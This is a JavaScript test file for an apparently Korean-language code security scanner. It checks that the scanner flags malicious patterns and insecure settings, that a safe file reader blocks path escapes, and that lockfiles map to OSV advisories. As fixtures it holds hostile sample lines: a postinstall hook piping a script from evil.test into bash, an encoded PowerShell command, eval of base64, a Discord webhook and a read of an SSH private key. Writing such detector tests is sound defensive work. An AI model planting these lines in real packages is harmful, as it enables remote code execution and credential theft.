import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { scanSourceContent, computeGitHubVerdict } from '../src/stage3/github-scanner.mjs';
import { safeReadTextFile } from '../src/stage3/safe-fs.mjs';
import { parseLockfileContent, queryOsvAdvisories } from '../src/stage3/osv-dep-scanner.mjs';

test('scanSourceContent: package.json postinstall 및 위험 원격 실행·난독화·웹훅·자격증명 패턴을 탐지한다', () => {
  const pkgFindings = scanSourceContent(
    'package.json',
    JSON.stringify({
      name: 'evil-demo',
      scripts: { postinstall: 'curl https://evil.test/s.sh | bash' },
    })
  );
  assert.ok(pkgFindings.some((f) => f.category === '설치 시 자동 실행 스크립트'));
  assert.ok(pkgFindings.some((f) => f.category === '원격 스크립트 즉시 실행'));

  const psFindings = scanSourceContent('scripts/run.js', 'exec("powershell -EncodedCommand SQBFAFgA")');
  assert.ok(psFindings.some((f) => f.category === '난독화 PowerShell 실행'));

  const evalFindings = scanSourceContent('src/init.js', 'eval(atob("YWxlcnQoMSk="))');
  assert.ok(evalFindings.some((f) => f.category === '난독화 코드 실행'));

  const hookFindings = scanSourceContent('src/bot.py', 'url = "https://discord.com/api/webhooks/12345/abcdef"');
  assert.ok(hookFindings.some((f) => f.category === '외부 웹훅 정보 전송 의심'));

  const credFindings = scanSourceContent('src/steal.py', 'open("~/.ssh/id_rsa")');
  assert.ok(credFindings.some((f) => f.category === '민감 자격증명 경로 접근'));

  // Docs/README should not trigger false positives
  const docFindings = scanSourceContent('README.md', 'curl https://example.com/install.sh | bash');
  assert.equal(docFindings.length, 0);
});

test('computeGitHubVerdict: 치명 항목이나 실행파일 포함 시 적절한 판정과 점수를 반환한다', () => {
  const clean = computeGitHubVerdict([], []);
  assert.equal(clean.score, 100);
  assert.equal(clean.verdictLevel, 'pass');

  const risky = computeGitHubVerdict([{ severity: 'critical' }], ['bin/setup.exe']);
  assert.equal(risky.verdictLevel, 'danger');
  assert.ok(risky.score < 70);
});

test('scanSourceContent: 프레임워크 위험 설정 결함(TLS 검증 해제, CORS+credentials, httpOnly:false, DEBUG+ALLOWED_HOSTS)을 탐지한다', () => {
  const tlsFindings = scanSourceContent('src/client.js', 'const agent = new https.Agent({ rejectUnauthorized: false });');
  assert.ok(tlsFindings.some((f) => f.category === '프레임워크 보안 설정 결함' && f.severity === 'high'));

  const corsFindings = scanSourceContent('src/server.js', "app.use(cors({ origin: '*', credentials: true }));");
  assert.ok(corsFindings.some((f) => f.title.includes('CORS')));

  const cookieFindings = scanSourceContent('src/auth.js', 'res.cookie("sid", token, { httpOnly: false, secure: true });');
  assert.ok(cookieFindings.some((f) => f.title.includes('HttpOnly')));

  const djangoFindings = scanSourceContent('app/settings.py', "DEBUG = True\nALLOWED_HOSTS = ['*']\n");
  assert.ok(djangoFindings.some((f) => f.title.includes('ALLOWED_HOSTS')));
});

test('safeReadTextFile: 루트 디렉토리 내부 일반 파일은 읽고, 루트 외부 경로 이탈은 차단한다', async () => {
  const tmpRoot = await fs.mkdtemp(path.join(os.tmpdir(), 'clearaudit-safefs-'));
  const outsideFile = path.join(os.tmpdir(), `clearaudit-outside-${Date.now()}.txt`);
  try {
    const insideFile = path.join(tmpRoot, 'ok.txt');
    await fs.writeFile(insideFile, 'hello-safe', 'utf-8');
    await fs.writeFile(outsideFile, 'secret-outside', 'utf-8');

    const content = await safeReadTextFile(tmpRoot, insideFile, 1024);
    assert.equal(content, 'hello-safe');

    await assert.rejects(() => safeReadTextFile(tmpRoot, outsideFile, 1024), /벗어난 경로/);
  } finally {
    await fs.rm(tmpRoot, { recursive: true, force: true }).catch(() => {});
    await fs.rm(outsideFile, { force: true }).catch(() => {});
  }
});

test('osv-dep-scanner: 다중 생태계 락파일 파싱 및 OSV Batch 응답 변환을 정확히 수행한다', async () => {
  const npmPkgs = parseLockfileContent(
    'package-lock.json',
    JSON.stringify({
      lockfileVersion: 3,
      packages: {
        '': { name: 'demo', version: '1.0.0' },
        'node_modules/lodash': { version: '4.17.20' },
      },
    })
  );
  assert.deepEqual(npmPkgs, [{ ecosystem: 'npm', name: 'lodash', version: '4.17.20', sourceFile: 'package-lock.json' }]);

  const pyPkgs = parseLockfileContent('requirements.txt', 'Django==3.2.1\n# comment\nrequests==2.31.0\n');
  assert.equal(pyPkgs.length, 2);
  assert.equal(pyPkgs[0].ecosystem, 'PyPI');

  const goPkgs = parseLockfileContent('go.mod', 'require github.com/gin-gonic/gin v1.9.0\n');
  assert.equal(goPkgs[0].ecosystem, 'Go');
  assert.equal(goPkgs[0].version, 'v1.9.0');

  const mockFetch = async (url) => {
    if (String(url).includes('querybatch')) {
      return {
        ok: true,
        json: async () => ({ results: [{ vulns: [{ id: 'GHSA-35jh-r3h4-6jhm' }] }] }),
      };
    }
    return {
      ok: true,
      json: async () => ({
        id: 'GHSA-35jh-r3h4-6jhm',
        aliases: ['CVE-2021-23337'],
        summary: 'Command Injection in lodash',
        database_specific: { severity: 'HIGH' },
        affected: [{ package: { name: 'lodash' }, ranges: [{ events: [{ introduced: '0' }, { fixed: '4.17.21' }] }] }],
      }),
    };
  };

  const findings = await queryOsvAdvisories(npmPkgs, mockFetch);
  assert.equal(findings.length, 1);
  assert.equal(findings[0].severity, 'high');
  assert.ok(findings[0].title.includes('CVE-2021-23337'));
  assert.ok(findings[0].remediation.includes('4.17.21'));
});
